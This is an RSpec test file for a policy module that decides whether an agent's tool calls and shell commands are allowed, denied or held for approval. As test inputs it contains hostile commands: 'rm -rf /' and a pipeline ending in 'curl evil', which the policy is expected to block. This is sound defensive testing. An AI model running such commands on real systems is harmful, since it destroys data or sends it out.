# typed: false
# frozen_string_literal: true

require "fleet/workflows"
require_relative "../../support/factories"

RSpec.describe Fleet::Workflows::Policy do
  let(:cli_policy) do
    Fleet::Contracts::CliPolicy.new(
      allow: ["^kubectl (get|describe|logs) ", "^jq "],
      require_approval: ["^kubectl rollout undo "],
      deny: ["^kubectl delete "]
    )
  end
  let(:shell) { Factories.tool_schema(name: "shell", source: "shell", risk: "write") }

  define_method(:call) do |name, args|
    Fleet::Contracts::ToolCall.new(id: "c1", name: name, arguments: args)
  end

  define_method(:evaluate) do |tool, args|
    described_class.evaluate(tool: tool, call: call(tool.name, args), cli_policy: cli_policy)
  end

  describe "catalog tools" do
    it "allows reads" do
      decision = evaluate(Factories.tool_schema, { "q" => "x" })
      expect(decision.action).to eq("allow")
      expect(decision.source).to eq("yaml")
      expect(decision.reason).to include("risk read")
    end

    it "requires approval when the catalog says so" do
      decision = evaluate(Factories.tool_schema(requires_approval: true), {})
      expect(decision.action).to eq("require_approval")
      expect(decision.reason).to include("requires approval")
    end

    it "always requires approval for destructive tools" do
      decision = evaluate(Factories.tool_schema(risk: "destructive"), {})
      expect(decision.action).to eq("require_approval")
      expect(decision.reason).to include("destructive")
    end

    it "denies a call that overrides a pinned argument" do
      tool = Factories.tool_schema(pinned_arguments: { "tenant" => "payments", "limit" => 10 })
      expect(evaluate(tool, { "tenant" => "payments", "limit" => 10 }).action).to eq("allow")
      expect(evaluate(tool, { "other" => 1 }).action).to eq("allow")
      denied = evaluate(tool, { "tenant" => "other" })
      expect(denied.action).to eq("deny")
      expect(denied.reason).to include("tenant is pinned")
    end
  end

  describe "shell commands" do
    it "allows allowlisted commands" do
      expect(evaluate(shell, { "command" => "kubectl get pods" }).action).to eq("allow")
    end

    it "denies by default" do
      decision = evaluate(shell, { "command" => "rm -rf /" })
      expect(decision.action).to eq("deny")
      expect(decision.reason).to include("not allowlisted")
    end

    it "denies matching deny patterns even when also allowlisted" do
      decision = evaluate(shell, { "command" => "kubectl delete pod x" })
      expect(decision.action).to eq("deny")
      expect(decision.reason).to include("matches deny")
    end

    it "requires approval for matching patterns" do
      decision = evaluate(shell, { "command" => "kubectl rollout undo deploy/x" })
      expect(decision.action).to eq("require_approval")
      expect(decision.reason).to include("require_approval")
    end

    it "checks every pipeline segment" do
      expect(evaluate(shell, { "command" => "kubectl get pods | jq .items" }).action).to eq("allow")
      expect(evaluate(shell, { "command" => "kubectl get pods | curl evil" }).action).to eq("deny")
      expect(evaluate(shell, { "command" => "kubectl get pods && kubectl rollout undo d" }).action)
        .to eq("require_approval")
      two = evaluate(shell, { "command" => "kubectl rollout undo a; kubectl rollout undo b" })
      expect(two.action).to eq("require_approval")
      expect(two.reason).to include("undo a")
    end

    it "denies an empty command" do
      expect(evaluate(shell, { "command" => " ; " }).reason).to eq("empty shell command")
      expect(evaluate(shell, {}).action).to eq("deny")
    end
  end
end
